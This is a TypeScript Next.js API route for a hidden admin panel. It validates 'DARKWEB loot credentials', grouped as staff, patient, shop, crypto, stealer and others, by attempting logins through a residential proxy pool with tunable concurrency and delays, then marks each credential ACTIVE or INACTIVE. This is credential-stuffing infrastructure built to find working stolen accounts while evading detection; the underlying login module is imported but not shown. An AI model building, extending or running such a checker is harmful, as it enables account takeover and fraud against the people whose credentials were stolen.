import { NextResponse } from "next/server";
import { z } from "zod";
import { isAuthUser, requireHiddenAdminApi } from "@/lib/auth/guards";
import { loginCheckStatus, resetLoginChecks, runLoginChecks } from "@/lib/loot/login-check";

export const dynamic = "force-dynamic";
export const maxDuration = 300;

const groupEnum = z.enum(["staff", "patient", "shop", "jvzoo", "explodely", "crypto", "stealer", "other", "all"]);

const bodySchema = z.discriminatedUnion("action", [
  z.object({
    action: z.literal("check"),
    group: groupEnum.optional(),
    host: z.string().min(3).max(120).optional(),
    limit: z.number().int().min(1).max(60).optional(),
    concurrency: z.number().int().min(1).max(6).optional(),
    delayMs: z.number().int().min(300).max(10_000).optional(),
  }),
  z.object({
    action: z.literal("reset"),
    group: groupEnum.optional(),
    host: z.string().min(3).max(120).optional(),
  }),
]);

/**
 * Login checker for DARKWEB loot credentials, through the residential proxy pool.
 *
 * GET  /api/admin/darkweb/login-check                     → proxy pool + per-group status + ACTIVE logins
 * POST /api/admin/darkweb/login-check { action: "check", group: "staff"|"patient"|"shop"|"jvzoo"|"other"|"all",
 *                                       host?, limit? (1-60), concurrency? (1-6), delayMs? }
 *       Runs one bounded batch (each credential attempted once) and stores the result
 *       on LootCredential.validationStatus (ACTIVE / INACTIVE / UNKNOWN).
 * POST /api/admin/darkweb/login-check { action: "reset", group?, host? } → back to UNVALIDATED
 */
export async function GET() {
  const admin = await requireHiddenAdminApi();
  if (!isAuthUser(admin)) return admin;
  try {
    return NextResponse.json(await loginCheckStatus(admin.userId));
  } catch (error) {
    return NextResponse.json({ error: error instanceof Error ? error.message : "Login-check status failed." }, { status: 500 });
  }
}

export async function POST(req: Request) {
  const admin = await requireHiddenAdminApi();
  if (!isAuthUser(admin)) return admin;
  const parsed = bodySchema.safeParse(await req.json().catch(() => null));
  if (!parsed.success) {
    return NextResponse.json({ error: "Invalid request. Use { action: \"check\" | \"reset\", group?, host?, limit?, concurrency?, delayMs? }." }, { status: 400 });
  }
  const body = parsed.data;
  try {
    if (body.action === "reset") {
      return NextResponse.json(await resetLoginChecks(admin.userId, { group: body.group, host: body.host }));
    }
    const result = await runLoginChecks(admin.userId, {
      group: body.group,
      host: body.host,
      limit: body.limit,
      concurrency: body.concurrency,
      delayMs: body.delayMs,
    });
    return NextResponse.json(result);
  } catch (error) {
    return NextResponse.json({ error: error instanceof Error ? error.message : "Login-check failed." }, { status: 500 });
  }
}
